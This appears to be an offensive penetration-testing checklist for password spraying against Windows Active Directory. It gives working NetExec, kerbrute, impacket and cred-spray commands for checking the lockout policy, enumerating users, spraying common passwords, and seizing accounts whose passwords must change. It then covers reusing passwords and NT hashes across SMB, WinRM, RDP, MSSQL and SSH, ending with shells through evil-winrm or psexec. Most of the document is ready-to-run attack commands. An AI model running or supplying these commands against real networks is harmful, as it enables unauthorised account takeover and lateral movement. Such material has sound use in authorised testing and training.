# Password spraying

## The lockout policy first
At the pwn-broker prompt: tool install netexec, tool install impacket and tool install cred-spray.
nxc smb <DCIP> -u '' -p '' --pass-pol
nxc smb <DCIP> -d <Domain> -u '<Username>' -p '<Password>' --pass-pol
From a shell on a domain-joined Windows host:
net accounts /domain
- [ ] Threshold 5 with a 30-minute reset: three guesses per user in each 30 minutes, no more
- [ ] Threshold 0 or None: no lockout, and I still go slowly
- [ ] Each round's time written down, so the next waits out the reset

## Users to spray
- [ ] users.txt from :Pb smb or :Pb ldap, or built from names with :Pb wordlists
With no credential, valid names over Kerberos (tool install kerbrute, at the pwn-broker prompt):
kerbrute userenum -d <Domain> --dc <DCIP> /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -o kerbrute.log
grep VALID kerbrute.log | awk '{print $NF}' | cut -d@ -f1 | sort -u > users.txt

## Spray
One password in spray.txt, every user once, carrying on after a hit:
nxc smb <DCIP> -d <Domain> -u users.txt -p 'THE-GUESS' --continue-on-success
Or a bounded, explicit SMB endpoint with cred-spray. The dry run opens no network connections:
cred-spray -t <DCIP>:445:smb -d <Domain> -U users.txt -P spray.txt --no-scan --dry-run --mask-creds --show-all
cred-spray -t <DCIP>:445:smb -d <Domain> -U users.txt -P spray.txt --no-scan --delay 2 --max-attempts "$(wc -l < users.txt)" --mask-creds -o cred-spray-smb.json
- [ ] The cap is one attempt per user for this one-password round; the delay does not replace waiting out the domain's reset window between rounds
- [ ] --fail-limit is a rejected-credential budget, not a lockout guarantee, and parallel endpoints can finish attempts already in flight
Each user's name as their password, paired line by line:
nxc smb <DCIP> -d <Domain> -u users.txt -p users.txt --no-bruteforce --continue-on-success
Known pairs, username:password or username::nthash one per line in credentials.txt:
cred-spray -t <DCIP>:445:smb -d <Domain> -C credentials.txt --no-scan --dry-run --mask-creds --show-all
cred-spray -t <DCIP>:445:smb -d <Domain> -C credentials.txt --no-scan --max-attempts "$(wc -l < credentials.txt)" --mask-creds -o cred-spray-pairs.json
Over Kerberos, stopping if any account comes back locked:
kerbrute passwordspray --safe -d <Domain> --dc <DCIP> users.txt 'THE-GUESS'
- [ ] Candidates for THE-GUESS: season and year, such as Autumn2026!, month and year, Welcome1, Password1, the company's name with digits
- [ ] Every password I have found anywhere, before any guess

## Read the result
- [ ] [+] from NetExec or SUCCESS from cred-spray: the password is right; OPEN means only that no credential was required
- [ ] (Pwn3d!): right, and a local administrator on that host
- [ ] STATUS_PASSWORD_MUST_CHANGE or STATUS_PASSWORD_EXPIRED: right, and it must be changed before use
- [ ] STATUS_ACCOUNT_DISABLED: right, on a disabled account, so try it on other accounts
- [ ] STATUS_ACCOUNT_LOCKED_OUT or LOCKED: stop at once
- [ ] ERROR and TIMEOUT are not rejected passwords; --show-all and the JSON separate them from FAILURE and SKIPPED

## A password that must change
The account the spray found is now mine: filled in as <Username> and <Password>.
impacket-changepasswd '<Domain>/<Username>:<Password>@<DCIP>' -newpass 'Pwned123!'
smbpasswd -r <DCIP> -U '<Username>'
nxc smb <DCIP> -d <Domain> -u '<Username>' -p 'Pwned123!'

## Reuse everything I hold
Every host I know of goes in targets.txt, one per line.
nxc smb targets.txt -d <Domain> -u '<Username>' -p '<Password>' --continue-on-success
nxc smb targets.txt -d <Domain> -u users.txt -H hashes.txt --continue-on-success | tee nxc-smb.txt
nxc smb targets.txt -u '<Username>' -H '<Hash>' --local-auth --continue-on-success
nxc smb targets.txt -u '<Username>' -p '<Password>' --local-auth --continue-on-success
grep -F '[+]' nxc-smb.txt
For one plan across protocols, endpoints.txt holds explicit host:port:service lines such as dc01.corp.local:445:smb and web01.corp.local:22:ssh:
cred-spray -T endpoints.txt -C credentials.txt --no-scan --dry-run --mask-creds --show-all
cred-spray -T endpoints.txt -C credentials.txt --no-scan --max-attempts THE-CAP --mask-creds -o cred-spray-reuse.json
- [ ] Set THE-CAP to endpoints times credentials before the run; add --delay SECONDS and a wait between rounds from the lockout policy
- [ ] --nxc selects NetExec where supported; WinRM with an NT hash needs --nxc or the explicit evil-winrm module, not the native WinRM backend
Other services, with the same credential:
nxc winrm targets.txt -d <Domain> -u '<Username>' -p '<Password>' --continue-on-success
nxc rdp targets.txt -d <Domain> -u '<Username>' -p '<Password>' --continue-on-success
nxc mssql targets.txt -d <Domain> -u '<Username>' -p '<Password>' --continue-on-success
nxc ssh targets.txt -u '<Username>' -p '<Password>' --continue-on-success
nxc ldap <DCIP> -d <Domain> -u '<Username>' -p '<Password>'
- [ ] A hit with (Pwn3d!) or on WinRM: a shell with evil-winrm or impacket-psexec
